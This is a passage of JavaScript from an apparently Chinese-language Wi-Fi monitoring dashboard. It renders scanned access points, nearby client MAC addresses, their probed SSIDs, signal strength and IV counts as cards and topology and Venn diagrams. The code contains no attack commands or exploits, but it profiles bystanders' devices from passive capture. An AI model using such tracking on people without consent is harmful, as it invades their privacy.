      + '<span class="badge" style="background:rgba(34,197,94,0.15);color:#4ade80;">扫描 ' + (it.scan_count || 0) + ' 次 / ' + fmtDur(it.total_scan_seconds) + '</span>'
      + '<span class="badge" style="background:rgba(59,130,246,0.15);color:#93c5fd;">用户 ' + clients.length + '</span>'
      + '</div>'
      + '<div style="margin-top:8px;font-size:11px;color:var(--text3);">'
      + (it.vendor ? esc(it.vendor) + ' · ' : '')
      + '最佳 <span class="badge" style="background:' + rssiBg(it.best_rssi) + ';color:' + rssiTone(it.best_rssi) + ';font-size:10px;">'
      + (it.best_rssi === null || it.best_rssi === undefined ? '—' : it.best_rssi) + ' dBm</span> / 最近 '
      + '<span class="badge" style="background:' + rssiBg(it.last_rssi) + ';color:' + rssiTone(it.last_rssi) + ';font-size:10px;">'
      + (it.last_rssi === null || it.last_rssi === undefined ? '—' : it.last_rssi) + ' dBm</span>'
      + ' · Beacons ' + (it.beacons || 0) + ' / IV ' + (it.ivs || 0)
      + (it.lan_ip ? ' · LAN ' + esc(it.lan_ip) : '') + '</div>'
      + '<div style="margin-top:6px;font-size:11px;color:var(--text3);">首次 ' + esc(it.first_seen || '—') + ' · 最近 ' + esc(it.last_seen || '—') + '</div>'
      + '<details style="margin-top:10px;">'
      + '<summary style="cursor:pointer;font-size:12px;color:var(--text2);font-weight:500;">客户端详情 ' + clients.length + ' 个（点开展开）</summary>'
      + (clients.length ? clientDetailTable(clients) : '<div style="margin-top:8px;font-size:11px;color:var(--text3);">本热点还没有捕获到客户端</div>')
      + '</details>'
      + '<div style="margin-top:8px;font-size:11px;color:var(--text3);">最近扫描：'
      + scans.slice(-4).map(s => esc(s.at) + ' (' + s.duration + 's, ' + s.client_count + ' 客户端, '
          + (s.rssi === null || s.rssi === undefined ? '—' : s.rssi) + ' dBm)').join(' · ') + '</div>'
      + '</div>';
  });
  box.innerHTML = html;
}

function buildDevices(items) {
  const map = new Map();
  items.forEach(ap => {
    const cl = ap.clients || {};
    Object.keys(cl).forEach(mac => {
      const c = cl[mac];
      let d = map.get(mac);
      if (!d) {
        d = {mac: mac, vendor: c.vendor || '', aps: [], first_seen: c.first_seen || '', last_seen: c.last_seen || '', seen: 0};
        map.set(mac, d);
      }
      d.vendor = d.vendor || c.vendor || '';
      d.aps.push({bssid: ap.bssid, essid: ap.essid, channel: ap.channel, auth_mode: ap.auth_mode, last_seen: ap.last_seen, rssi: c.last_rssi});
      if (c.last_rssi !== null && c.last_rssi !== undefined && (d.best_rssi === undefined || c.last_rssi > d.best_rssi)) d.best_rssi = c.last_rssi;
      if (c.first_seen && (!d.first_seen || c.first_seen < d.first_seen)) d.first_seen = c.first_seen;
      if (c.last_seen && c.last_seen > d.last_seen) d.last_seen = c.last_seen;
      d.seen += Number(c.seen) || 0;
    });
  });
  // 未关联/探测中的设备也进入拓扑，避免只有 AP 客户端才显示
  (libDevices || []).forEach(dev => {
    const mac = String(dev.mac || '').toLowerCase();
    if (!mac) return;
    let d = map.get(mac);
    if (!d) {
      d = {mac: mac, vendor: dev.vendor || '', aps: [], first_seen: dev.first_seen || '', last_seen: dev.last_seen || '', seen: 0};
      map.set(mac, d);
    }
    d.vendor = d.vendor || dev.vendor || '';
    d.first_seen = d.first_seen || dev.first_seen || '';
    d.last_seen = dev.last_seen || d.last_seen || '';
    d.seen = Math.max(d.seen, Number(dev.seen) || 0);
    if (dev.best_rssi !== null && dev.best_rssi !== undefined) d.best_rssi = dev.best_rssi;
    d.association = dev.association || (d.aps.length ? 'associated' : 'none');
    d.current_bssid = dev.current_bssid || '';
    d.current_essid = dev.current_essid || '';
    d.probed_essids = dev.probed_essids || [];
  });
  return Array.from(map.values());
}

function deviceTopologySvg(d) {
  const shown = d.aps.slice(0, 8);
  const rowH = 46;
  const h = shown.length ? Math.max(90, shown.length * rowH + 20) : 130;
  const cy = shown.length ? Math.round(h / 2) : 92;
  let s = '<svg viewBox="0 0 680 ' + h + '" style="width:100%;max-width:700px;height:auto;display:block;margin-top:8px;">';
  if (!shown.length) {
    s += '<text x="340" y="34" text-anchor="middle" font-size="11" fill="#fbbf24">未关联任何 AP（当前只在 Probe 探测）</text>';
  }
  shown.forEach((ap, i) => {
    const ay = 24 + i * rowH;
    const color = rssiTone(ap.rssi);
    s += '<line x1="172" y1="' + cy + '" x2="352" y2="' + ay + '" stroke="' + color + '" stroke-opacity="0.5" stroke-width="1.5"/>';
    s += '<circle cx="352" cy="' + ay + '" r="4" fill="' + color + '"/>';
    const name = (ap.essid || '(隐藏 SSID)').slice(0, 18);
    s += '<text x="364" y="' + (ay + 1) + '" font-size="11" fill="#cbd5e1">' + esc(name) + '</text>';
    s += '<text x="364" y="' + (ay + 15) + '" font-size="10" fill="#94a3b8" font-family="Cascadia Code, JetBrains Mono, Consolas, monospace">CH' + esc(ap.channel) + ' · ' + esc(ap.bssid) + '</text>';
  });
  s += '<rect x="8" y="' + (cy - 19) + '" width="164" height="38" rx="9" fill="#0f172a" stroke="#3b82f6"/>';
  s += '<text x="16" y="' + (cy - 4) + '" font-size="11" fill="#93c5fd" font-family="Cascadia Code, JetBrains Mono, Consolas, monospace">' + esc(d.mac) + '</text>';
  s += '<text x="16" y="' + (cy + 11) + '" font-size="10" fill="#94a3b8">' + esc((d.vendor || '未知厂商').slice(0, 22)) + '</text>';
  s += '</svg>';
  return s;
}

function rssiTone(v) {
  if (v === null || v === undefined || !Number.isFinite(Number(v))) return '#6b7280';
  const n = Number(v);
  if (n >= -55) return '#22c55e';
  if (n >= -70) return '#eab308';
  if (n >= -85) return '#ef4444';
  return '#6b7280';
}

function rssiBg(v) {
  const c = rssiTone(v);
  if (c === '#22c55e') return 'rgba(34,197,94,0.15)';
  if (c === '#eab308') return 'rgba(234,179,8,0.15)';
  if (c === '#ef4444') return 'rgba(239,68,68,0.15)';
  return 'rgba(107,114,128,0.18)';
}

function apRelationSets(ap) {
  const bssid = String(ap.bssid || '').toLowerCase();
  const essid = String(ap.essid || '').trim();
  const clients = ap.clients || {};
  const ever = new Set();
  Object.keys(clients).forEach(m => ever.add(String(m).toLowerCase()));
  const current = new Set();
  const probe = new Set();
  (libDevices || []).forEach(dev => {
    const mac = String(dev.mac || '').toLowerCase();
    if (!mac) return;
    if (String(dev.association || 'none') === 'associated' &&
        String(dev.current_bssid || '').toLowerCase() === bssid) current.add(mac);
    if (String(dev.last_bssid || '').toLowerCase() === bssid) ever.add(mac);
    if (essid) {
      const plist = Array.isArray(dev.probed_essids) ? dev.probed_essids : [];
      if (plist.some(x => String(x).toLowerCase() === essid.toLowerCase())) probe.add(mac);
    }
  });
  current.forEach(m => ever.add(m));
  const a = [...current];
  const bOnly = [...ever].filter(m => !current.has(m));
  const cOnly = [...probe].filter(m => !ever.has(m));
  const aC = a.filter(m => probe.has(m));
  const bC = bOnly.filter(m => probe.has(m));
  let d = 0;
  (libDevices || []).forEach(dev => {
    const assoc = String(dev.association || 'none');
    const plist = Array.isArray(dev.probed_essids) ? dev.probed_essids : [];
    if (assoc !== 'associated' && !plist.length) d += 1;
  });
  return {a: a.length, b: ever.size, bOnly: bOnly.length, c: probe.size, cOnly: cOnly.length,
          aC: aC.length, bC: bC.length, d: d, hidden: !essid};
}

function apTopologySvg(ap, relation) {
  const r = relation || apRelationSets(ap);
  let s = '<svg viewBox="0 0 680 282" style="width:100%;max-width:700px;height:auto;display:block;margin-top:8px;">';
  // B：曾经关联过这个 AP（大圈，包含 A）
  s += '<ellipse cx="235" cy="140" rx="145" ry="108" fill="rgba(59,130,246,0.10)" stroke="#3b82f6" stroke-opacity="0.75" stroke-width="1.5"/>';
  // C：探测过这个 AP 的 SSID（另一个圈，与 B 可重叠）
  s += '<circle cx="460" cy="140" r="96" fill="rgba(234,179,8,0.10)" stroke="#eab308" stroke-opacity="0.75" stroke-width="1.5"/>';
  // A：当前已关联（严格画在 B 里面）
  s += '<ellipse cx="305" cy="140" rx="62" ry="52" fill="rgba(34,197,94,0.16)" stroke="#22c55e" stroke-width="1.8"/>';
  s += '<text x="150" y="42" font-size="12" fill="#93c5fd">B 曾关联过</text>';
  s += '<text x="150" y="59" font-size="10" fill="#94a3b8">含 A，共 ' + r.b + ' 台</text>';
  s += '<text x="305" y="132" text-anchor="middle" font-size="11" fill="#86efac">A 当前已关联</text>';
  s += '<text x="305" y="155" text-anchor="middle" font-size="18" font-weight="700" fill="#22c55e">' + r.a + '</text>';
  s += '<text x="505" y="42" font-size="12" fill="#facc15">C 探测过此 SSID</text>';
  s += '<text x="505" y="59" font-size="10" fill="#94a3b8">' + (r.hidden ? '隐藏 SSID，无法匹配' : 'Probe 证据，不等于连上') + '</text>';
  s += '<text x="150" y="185" font-size="10.5" fill="#93c5fd">B−A 历史未连</text>';
  s += '<text x="150" y="204" font-size="17" font-weight="700" fill="#3b82f6">' + r.bOnly + '</text>';
  s += '<text x="500" y="185" font-size="10.5" fill="#facc15">C−B 仅探测</text>';
  s += '<text x="500" y="204" font-size="17" font-weight="700" fill="#eab308">' + r.cOnly + '</text>';
  if (r.aC > 0) {
    s += '<text x="372" y="113" font-size="9.5" fill="#a7f3d0">A∩C ' + r.aC + '</text>';
  }
  if (r.bC > 0) {
    s += '<text x="372" y="178" font-size="9.5" fill="#fde68a">B−A∩C ' + r.bC + '</text>';
  }
  // D 不进入 Venn 主体：它不是这个 AP 的成员，只是 monitor 的未判定观测
  s += '<rect x="22" y="250" width="636" height="22" rx="11" fill="rgba(107,114,128,0.08)" stroke="rgba(107,114,128,0.55)" stroke-dasharray="4 3"/>';
  s += '<text x="340" y="265" text-anchor="middle" font-size="10" fill="#9ca3af">D 仅监测到 ' + r.d + ' 台 · 全局，不归属本 AP · 不是设备自己看到 AP</text>';
  s += '</svg>';
  return s;
}

function renderAPTopology() {
  const rows = [...libItems].map(ap => ({ap: ap, r: apRelationSets(ap)}));
  rows.sort((x, y) => {
    if (y.r.a !== x.r.a) return y.r.a - x.r.a;
    if (y.r.b !== x.r.b) return y.r.b - x.r.b;
    return String(y.ap.last_seen || '') > String(x.ap.last_seen || '') ? 1 : -1;
  });
  const totalA = rows.reduce((n, x) => n + x.r.a, 0);
  const totalB = rows.reduce((n, x) => n + x.r.b, 0);
  const totalC = rows.reduce((n, x) => n + x.r.c, 0);
  const totalD = rows.length ? rows[0].r.d : 0;
  document.getElementById('lib-status').textContent = '热点 ' + rows.length + ' 个 · A 当前合计 ' + totalA
    + ' · B 曾关联合计（按热点累计）' + totalB + ' · C 探测合计（按热点累计）' + totalC + ' · D 全局仅监测 ' + totalD + '（不归属单 AP）';
  const box = document.getElementById('lib-list');
  if (!rows.length) {
    box.innerHTML = '<div class="empty-state"><div class="icon">📡</div><div>库里还没有热点记录，先扫描一次</div></div>';
    return;
  }
  let html = '<div class="detail-note warn" style="margin-bottom:10px;">关系口径：A ⊆ B；C 与 A、B 可重叠；D 是 monitor 看到设备，但没有任何关联/Probe 证据，不能归属某个 AP，所以放在 Venn 外面。</div>';
  rows.forEach(({ap, r}) => {
    html += '<div style="background:var(--bg2);border:1px solid var(--border);border-radius:10px;padding:14px;margin-bottom:10px;">'
      + '<div style="display:flex;gap:10px;flex-wrap:wrap;align-items:center;">'
      + '<strong>' + esc(ap.essid || '(隐藏 SSID)') + '</strong>'
      + '<span style="font-family:var(--font-code);font-size:13px;color:var(--accent);">' + esc(ap.bssid) + '</span>'
      + '<span class="badge badge-blue">CH ' + esc(ap.channel || '?') + '</span>'
      + '<span class="badge">' + (ap.frequency || 0) + ' MHz</span>'
      + '<span class="badge">' + esc(ap.auth_mode || '—') + '</span>'
      + deviceTypeBadge(ap)
      + (ap.vendor ? '<span style="font-size:11px;color:var(--text2);">' + esc(ap.vendor) + '</span>' : '')
      + '<span class="badge" style="background:rgba(34,197,94,0.15);color:#4ade80;">A 当前 ' + r.a + '</span>'
      + '<span class="badge" style="background:rgba(59,130,246,0.15);color:#93c5fd;">B 曾关联 ' + r.b + '</span>'
      + '<span class="badge" style="background:rgba(234,179,8,0.15);color:#facc15;">C 探测 ' + r.c + '</span>'
      + '<span class="badge" style="background:' + rssiBg(ap.best_rssi) + ';color:' + rssiTone(ap.best_rssi) + ';">最佳 ' + (ap.best_rssi === null || ap.best_rssi === undefined ? '—' : ap.best_rssi) + ' dBm</span>'
      + '</div>'
      + '<div style="margin-top:6px;font-size:11px;color:var(--text3);">首次 ' + esc(ap.first_seen || '—')
      + ' · 最近 ' + esc(ap.last_seen || '—') + ' · 记录 ' + (ap.scan_count || 0) + ' 次</div>'
      + '<div style="margin-top:6px;font-size:11px;color:var(--text3);">'
      + 'B−A 历史未连 <b style="color:#93c5fd;">' + r.bOnly + '</b>'
      + ' · C−B 仅探测 <b style="color:#facc15;">' + r.cOnly + '</b>'
      + ' · A∩C <b style="color:#86efac;">' + r.aC + '</b>'
      + ' · B−A∩C <b style="color:#fde68a;">' + r.bC + '</b>'
      + '</div>'
      + apTopologySvg(ap, r)
      + '</div>';
  });
  box.innerHTML = html;
}

function shortMac(mac) {
  const p = String(mac || '').split(':');
  return p.slice(-3).join(':');
}

function buildOverviewData() {
  const groups = [];
  const byKey = new Map();
  libItems.forEach(ap => {
    const bssid = String(ap.bssid || '').toLowerCase();
    const essid = String(ap.essid || '').trim();
    const key = essid ? 'ssid:' + essid.toLowerCase() : 'bssid:' + bssid;
    let g = byKey.get(key);
    if (!g) {
      g = {
        key: key,
        essid: essid,
        label: essid || ('(隐藏 ' + shortMac(bssid) + ')'),
        bssids: new Set(),
        aps: [],
        ever: new Set(),
        current: new Set(),
        probes: new Set()
      };
      byKey.set(key, g);
      groups.push(g);
    }
    g.bssids.add(bssid);
    g.aps.push(ap);
    Object.keys(ap.clients || {}).forEach(m => g.ever.add(String(m).toLowerCase()));
  });

  const byBssid = new Map();
  groups.forEach(g => g.bssids.forEach(b => byBssid.set(b, g)));
  const devices = [];
  (libDevices || []).forEach(dev => {
    const mac = String(dev.mac || '').toLowerCase();
    if (!mac) return;
    const assoc = String(dev.association || 'none') === 'associated';
    const currentBssid = String(dev.current_bssid || '').toLowerCase();
    const currentGroup = assoc ? byBssid.get(currentBssid) : null;
    if (currentGroup) {
      currentGroup.current.add(mac);
      currentGroup.ever.add(mac);
    }
    const probes = Array.isArray(dev.probed_essids)
      ? dev.probed_essids.map(x => String(x)).filter(Boolean)
      : [];
    const everGroups = groups.filter(g => g.ever.has(mac));
    const probeGroups = groups.filter(g => g.essid && probes.some(s => s.toLowerCase() === g.essid.toLowerCase()));
    probeGroups.forEach(g => g.probes.add(mac));
    const isD = !currentGroup && !everGroups.length && !probes.length;
    devices.push({mac: mac, dev: dev, currentGroup: currentGroup, everGroups: everGroups,
                  probeGroups: probeGroups, probes: probes, isD: isD});
  });

  groups.forEach(g => {
    g.a = g.current.size;
    g.b = g.ever.size;
    g.c = g.probes.size;
    g.bOnly = [...g.ever].filter(m => !g.current.has(m)).length;
    g.cOnly = [...g.probes].filter(m => !g.ever.has(m)).length;
    const rssis = g.aps.map(a => Number(a.best_rssi))
      .filter(v => Number.isFinite(v) && v >= -100 && v <= -2);
    g.best_rssi = rssis.length ? Math.max(...rssis) : null;
    g.channels = [...new Set(g.aps.map(a => a.channel).filter(v => Number(v) > 0))]
      .sort((a, b) => Number(a) - Number(b));
    const typeLabels = [...new Set(g.aps.map(a => String(a.device_type_label || '').trim())
      .filter(x => x && x !== '未知'))];
    g.apTypeLabel = typeLabels.length ? typeLabels.join(' / ') : '未知 AP';
  });

  return {groups: groups, devices: devices, dCount: devices.filter(x => x.isD).length};
}

function overviewEdgeSvg(from, g, kind, bend) {
  // 肚子是圆角矩形：从设备中心向矩形边界求交，不能再用椭圆半径
  const dx = from.x - g.cx;
  const dy = from.y - g.cy;
  const ax = Math.max(Math.abs(dx), 0.0001);
  const ay = Math.max(Math.abs(dy), 0.0001);
  const t = Math.min(Math.max(4, g.rx - 3) / ax, Math.max(4, g.ry - 3) / ay);
  const ex = g.cx + dx * t;
  const ey = g.cy + dy * t;
  const color = kind === 'history' ? '#3b82f6' : '#eab308';
  const dash = kind === 'history' ? 'stroke-dasharray="6 4"' : 'stroke-dasharray="3 4"';
  const marker = kind === 'probe' ? ' marker-end="url(#ovProbeArrow)"' : '';
  if (bend) {
    const mx = (from.x + ex) / 2;
    const my = (from.y + ey) / 2 + bend;
    return '<path d="M' + from.x + ' ' + from.y + ' Q' + mx + ' ' + my + ' ' + ex + ' ' + ey
      + '" fill="none" stroke="' + color + '" stroke-opacity="0.62" stroke-width="1.2" ' + dash + marker + '/>';
  }
  return '<line x1="' + from.x + '" y1="' + from.y + '" x2="' + ex + '" y2="' + ey
    + '" stroke="' + color + '" stroke-opacity="0.6" stroke-width="1.2" ' + dash + marker + '/>';
}

function overviewNodeSvg(d, p) {
  const dev = d.dev || {};
  const isCurrent = !!d.currentGroup;
  const color = isCurrent ? '#22c55e'
    : (d.everGroups.length ? '#3b82f6' : (d.probes.length ? '#eab308' : '#6b7280'));
  const fill = isCurrent ? 'rgba(34,197,94,0.20)'
    : (d.everGroups.length ? 'rgba(59,130,246,0.16)' : (d.probes.length ? 'rgba(234,179,8,0.16)' : 'rgba(107,114,128,0.18)'));
  const type = String(dev.device_type_label || '未知');
  const title = d.mac + ' · ' + type
    + (isCurrent ? ' · 当前 ' + (dev.current_essid || dev.current_bssid || '') : '')
    + (d.probes.length ? ' · Probe ' + d.probes.join(', ') : '');
  return '<g style="cursor:pointer" onclick="openDeviceDetail(\'' + esc(d.mac) + '\')">'
    + '<rect x="' + (p.x - 58) + '" y="' + (p.y - 7) + '" width="116" height="15" rx="7" fill="' + fill + '" stroke="' + color + '" stroke-opacity="0.8"/>'
    + '<circle cx="' + (p.x - 48) + '" cy="' + p.y + '" r="2.2" fill="' + color + '"/>'
    + '<text x="' + (p.x - 42) + '" y="' + (p.y + 3.5) + '" font-size="9" font-family="Cascadia Code, JetBrains Mono, Consolas, monospace" fill="#e2e8f0">' + esc(shortMac(d.mac)) + '</text>'
    + '<title>' + esc(title) + '</title>'
    + '</g>';
}

function renderOverviewMap() {
  const data = buildOverviewData();
  const groups = data.groups.sort((x, y) => (y.a - x.a) || (y.b - x.b) || x.label.localeCompare(y.label));
  globalThis._overviewGroups = groups;
  const box = document.getElementById('lib-list');
  const totalA = groups.reduce((n, g) => n + g.a, 0);
  const totalB = groups.reduce((n, g) => n + g.b, 0);
  const totalC = data.devices.filter(d => d.probes.length).length;
  document.getElementById('lib-status').textContent = '总览Venn：' + groups.length + ' 个热点名 / '
    + libItems.length + ' 个 BSSID · 设备 ' + data.devices.length + ' 台 · A 当前 ' + totalA
    + ' · B 曾关联 ' + totalB + ' · C Probe ' + totalC + ' · D 仅监测 ' + data.dCount;
  if (!groups.length) {
    box.innerHTML = '<div class="empty-state"><div class="icon">🗺️</div><div>库里还没有热点记录，先扫描一次</div></div>';
    return;
  }

  const W = 1440;
  const top = 118;
  const cellH = 230;
  const cols = Math.min(4, Math.max(1, groups.length));
  const rows = Math.ceil(groups.length / cols);
  const cellW = W / cols;
  groups.forEach((g, i) => {
    const c = i % cols;
    const r = Math.floor(i / cols);
    g.cx = cellW * (c + 0.5);
    g.cy = top + r * cellH + 90;
    const k = Math.min(g.a, 7);
    // 圆角矩形而不是椭圆：同样容纳名字/类型/客户端，但横向和纵向都不浪费
    g.rx = Math.min(136, cellW / 2 - 22);
    g.ry = 76 + Math.min(k, 4) * 3;
  });

  const outer = data.devices.filter(d => !d.currentGroup);
  const knownSSIDs = new Set(groups.filter(g => g.essid).map(g => g.essid.toLowerCase()));
  const targetMap = new Map();
  data.devices.forEach(d => {
    d.probes.forEach(s => {
      const key = String(s).toLowerCase();
      if (!knownSSIDs.has(key) && !targetMap.has(key)) {
        targetMap.set(key, {ssid: String(s), cx: 0, cy: 0, rx: 100, ry: 14});
      }
    });
  });
  const targets = [...targetMap.values()];
  const bottomTop = top + rows * cellH + 18;
  const outerRowsN = Math.max(1, outer.length);
  const outerX = 560;
  const outerStartY = bottomTop + 82;
  const outerBottom = outerStartY + (outerRowsN - 1) * 34 + 22;
  const targetBottom = bottomTop + 68 + Math.max(0, targets.length - 1) * 38 + 22;
  const H = Math.max(bottomTop + 120, outerBottom + 24, targetBottom + 24);
  const pos = new Map();

  groups.forEach(g => {
    const list = [...g.current].sort();
    const dcols = list.length > 4 ? 2 : 1;
    const drows = Math.max(1, Math.ceil(list.length / dcols));
    const stepY = 18;
    const startY = g.cy - ((drows - 1) * stepY) / 2 + 8;
    list.forEach((mac, i) => {
      const c = i % dcols;
      const r = Math.floor(i / dcols);
      const x = g.cx + (c - (dcols - 1) / 2) * 118;
      const y = startY + r * stepY;
      pos.set(mac, {x: x, y: y, g: g});
    });
  });

  outer.forEach((d, i) => {
    pos.set(d.mac, {x: outerX, y: outerStartY + i * 34, g: null});
  });
  targets.forEach((t, i) => {
    t.cx = W - 190;
    t.cy = bottomTop + 68 + i * 38;
  });

  let edges = '';
  let probeEdgeSeq = 0;
  data.devices.forEach(d => {
    const from = pos.get(d.mac);
    if (!from) return;
    d.everGroups.forEach(g => {
      if (g !== d.currentGroup) edges += overviewEdgeSvg(from, g, 'history');
    });
    d.probeGroups.forEach(g => {
      if (g === d.currentGroup) return;
      if (d.everGroups.includes(g)) return;
      edges += overviewEdgeSvg(from, g, 'probe', ((probeEdgeSeq++ % 3) - 1) * 10);
    });
    d.probes.forEach(s => {
      const t = targetMap.get(String(s).toLowerCase());
      if (t) {
        // 未归属设备竖向平铺，目标也竖向排列：直线连接，避免弧线交叉/重叠
        edges += overviewEdgeSvg(from, t, 'probe', 0);
      }
    });
  });

  let svg = '<svg viewBox="0 0 ' + W + ' ' + H + '" style="width:100%;height:auto;display:block;">';
  svg += '<defs>'
    + '<pattern id="ovGrid" width="40" height="40" patternUnits="userSpaceOnUse">'
    + '<path d="M0 40H40V0" stroke="rgba(148,163,184,0.055)" fill="none"/></pattern>'
    + '<filter id="ovGlassShadow" x="-35%" y="-35%" width="170%" height="180%">'
    + '<feDropShadow dx="0" dy="6" stdDeviation="8" flood-color="#020617" flood-opacity="0.50"/></filter>'
    + '<linearGradient id="ovGlassSheen" x1="0" y1="0" x2="0" y2="1">'
    + '<stop offset="0" stop-color="#ffffff" stop-opacity="0.16"/>'
    + '<stop offset="0.44" stop-color="#ffffff" stop-opacity="0.035"/>'
    + '<stop offset="1" stop-color="#020617" stop-opacity="0.10"/></linearGradient>'
    + '<marker id="ovProbeArrow" markerWidth="8" markerHeight="8" refX="6" refY="4" orient="auto">'
    + '<path d="M0,0 L8,4 L0,8 z" fill="#eab308" fill-opacity="0.85"/></marker>'
    + '</defs>';
  svg += '<rect x="0" y="0" width="' + W + '" height="' + H + '" fill="rgba(11,18,32,0.45)"/>';
  svg += '<rect x="0" y="0" width="' + W + '" height="' + H + '" fill="url(#ovGrid)"/>';

  groups.forEach((g, i) => {
    const tone = rssiTone(g.best_rssi);
    const rr = Math.min(30, g.ry - 2);
    svg += '<g style="cursor:pointer" onclick="openOverviewAP(' + i + ')">';
    // liquid glass 圆角矩形：半透明 RSSI 底色 + 柔和投影 + 顶部高光 + 内侧亮边
    svg += '<rect x="' + (g.cx - g.rx) + '" y="' + (g.cy - g.ry)
      + '" width="' + (g.rx * 2) + '" height="' + (g.ry * 2)
      + '" rx="' + rr + '" fill="' + rssiBg(g.best_rssi) + '" stroke="' + tone
      + '" stroke-opacity="0.85" stroke-width="1.5" filter="url(#ovGlassShadow)"/>';
    svg += '<rect x="' + (g.cx - g.rx) + '" y="' + (g.cy - g.ry)
      + '" width="' + (g.rx * 2) + '" height="' + (g.ry * 2)
      + '" rx="' + rr + '" fill="url(#ovGlassSheen)" pointer-events="none"/>';
    svg += '<rect x="' + (g.cx - g.rx + 1.5) + '" y="' + (g.cy - g.ry + 1.5)
      + '" width="' + (g.rx * 2 - 3) + '" height="' + (g.ry * 2 - 3)
      + '" rx="' + Math.max(1, rr - 1.5) + '" fill="none" stroke="#ffffff" stroke-opacity="0.20" stroke-width="1" pointer-events="none"/>';
    svg += '<title>' + esc(g.label + ' · ' + (g.apTypeLabel || '未知 AP') + ' · A ' + g.a + ' / B ' + g.b + ' / C ' + g.c) + '</title>';
    svg += '</g>';
  });

  // 未归属设备不是肚子，只是底部竖向平铺的客户端；肚子只代表 AP/热点
  svg += edges;

  groups.forEach(g => {
    const label = g.label.length > 26 ? g.label.slice(0, 25) + '…' : g.label;
    const typeLabel = (g.apTypeLabel || '未知 AP');
    const typeShort = typeLabel.length > 22 ? typeLabel.slice(0, 21) + '…' : typeLabel;
    const channels = g.channels.length ? 'CH ' + g.channels.join('/') : 'CH ?';
    svg += '<text x="' + g.cx + '" y="' + (g.cy - g.ry + 16) + '" text-anchor="middle" font-size="12.5" font-weight="700" fill="#e2e8f0">' + esc(label) + '</text>';
    svg += '<text x="' + g.cx + '" y="' + (g.cy - g.ry + 31) + '" text-anchor="middle" font-size="9.5" fill="#fbbf24">' + esc(typeShort) + '</text>';
    svg += '<text x="' + g.cx + '" y="' + (g.cy - g.ry + 45) + '" text-anchor="middle" font-size="9" fill="#94a3b8">'
      + g.bssids.size + ' BSSID · ' + esc(channels) + '</text>';
    svg += '<text x="' + g.cx + '" y="' + (g.cy + g.ry - 9) + '" text-anchor="middle" font-size="9.5" fill="#cbd5e1">'
      + 'A ' + g.a + ' · B ' + g.b + ' · C ' + g.c + '</text>';
  });

  svg += '<rect x="34" y="' + (bottomTop + 18) + '" width="' + (W - 68) + '" height="' + (H - bottomTop - 32)
    + '" rx="14" fill="rgba(107,114,128,0.055)" stroke="rgba(107,114,128,0.45)" stroke-dasharray="5 5"/>';
  svg += '<text x="54" y="' + (bottomTop + 42) + '" font-size="11" fill="#9ca3af">未归属设备（竖向平铺，不放进肚子里）；右侧 = 未发现 AP 的 Probe 目标</text>';
  svg += '<text x="54" y="' + (bottomTop + 58) + '" font-size="10" fill="#6b7280">只有热点/AP 才是肚子；客户端只作为独立节点出现 · D 仅监测 ' + data.dCount + ' 台</text>';
  if (targets.length) {
    svg += '<text x="' + (W - 300) + '" y="' + (bottomTop + 42) + '" font-size="11" fill="#facc15">Probe 目标（未发现 AP）</text>';
  }
  svg += '<text x="' + outerX + '" y="' + (outerStartY - 12) + '" text-anchor="middle" font-size="10" fill="#9ca3af">未归属客户端</text>';

  data.devices.forEach(d => {
    const p = pos.get(d.mac);
    if (!p) return;
    svg += overviewNodeSvg(d, p);
  });

  targets.forEach(t => {
    const label = t.ssid.length > 24 ? t.ssid.slice(0, 23) + '…' : t.ssid;
    svg += '<rect x="' + (t.cx - 100) + '" y="' + (t.cy - 13) + '" width="200" height="26" rx="13" fill="rgba(234,179,8,0.10)" stroke="#eab308" stroke-opacity="0.7" stroke-dasharray="3 3"/>';
    svg += '<text x="' + t.cx + '" y="' + (t.cy + 4) + '" text-anchor="middle" font-size="9.5" fill="#facc15">? ' + esc(label) + '</text>';
  });
  svg += '</svg>';

  box.innerHTML = '<div class="detail-note warn" style="margin-bottom:10px;">每个热点名 = 一个肚子（肚子只代表 AP/热点）；肚子里只放 A 当前关联。B−A 历史用蓝色虚线、C Probe 用黄色点线挂在外面；未归属客户端在底部竖向平铺，不再放进肚子里。点肚子看热点详情，点设备看设备档案。一个设备只出现一次。</div>'
    + '<div style="overflow:auto;border:1px solid var(--border);border-radius:12px;background:#0b1220;">' + svg + '</div>'
    + '<div style="display:flex;gap:16px;flex-wrap:wrap;margin-top:10px;font-size:11px;color:var(--text3);">'
    + '<span><b style="color:#22c55e;">●</b> 当前连接，在肚子里</span>'
    + '<span><b style="color:#3b82f6;">┄</b> 曾经关联，当前未连此 AP</span>'
    + '<span><b style="color:#eab308;">┅→</b> 客户端 Probe 该 SSID</span>'
    + '<span><b style="color:#6b7280;">◌</b> D 仅监测，无关系线</span>'
    + '</div>';
}

function openOverviewAP(index) {
  const g = (globalThis._overviewGroups || [])[index];
  if (!g) return;
  const m = document.getElementById('device-modal');
  const body = document.getElementById('device-modal-body');
  const sub = document.getElementById('device-modal-sub');
  if (!m || !body) return;
  const title = m.querySelector('.modal-title');
  if (title) title.textContent = '热点详情 · ' + g.label;
  if (sub) sub.textContent = '同一个 SSID 的不同 BSSID（不同射频/AP），下面是每个 BSSID 的热点为中心 Venn；这不是两次扫描结果';
  const latestSeen = g.aps.map(a => String(a.last_seen || '')).filter(Boolean).sort().pop() || '';
  let html = '<div class="detail-note warn" style="margin-bottom:10px;">热点名：<b>' + esc(g.label)
    + '</b> · 类型：<b>' + esc(g.apTypeLabel || '未知 AP') + '</b> · ' + g.bssids.size + ' 个 BSSID · A 当前 ' + g.a + ' / B 曾关联 ' + g.b + ' / C Probe ' + g.c + '</div>'
    + '<div class="detail-note" style="margin-bottom:10px;">同一个 SSID 可能同时有 2.4G 和 5G 两个 BSSID（或两台 AP）。客户端关联是按 BSSID 统计的，所以会出现一个 BSSID 有客户端、另一个为 0；不是两次扫描。最近一次出现：<b>' + esc(latestSeen || '—') + '</b>。</div>';
  g.aps.forEach(ap => {
    const r = apRelationSets(ap);
    const clients = Object.keys(ap.clients || {}).sort();
    const isLatest = latestSeen && String(ap.last_seen || '') === latestSeen;
    const latestBadge = isLatest
      ? '<span class="badge" style="background:rgba(34,197,94,0.18);color:#4ade80;font-size:10px;">最新</span>'
      : '';
    html += '<div class="detail-section"><h4>'
      + esc(ap.essid || '(隐藏 SSID)') + ' <span style="font-family:var(--font-code);font-weight:400;color:var(--accent);">' + esc(ap.bssid) + '</span> '
      + getBandBadge(ap.channel) + ' ' + latestBadge + ' ' + deviceTypeBadge(ap)
      + ' <span class="badge" style="background:rgba(59,130,246,0.15);color:#60a5fa;font-size:10px;">客户端 ' + clients.length + '</span>'
      + '</h4>';
    html += '<div class="detail-kv">'
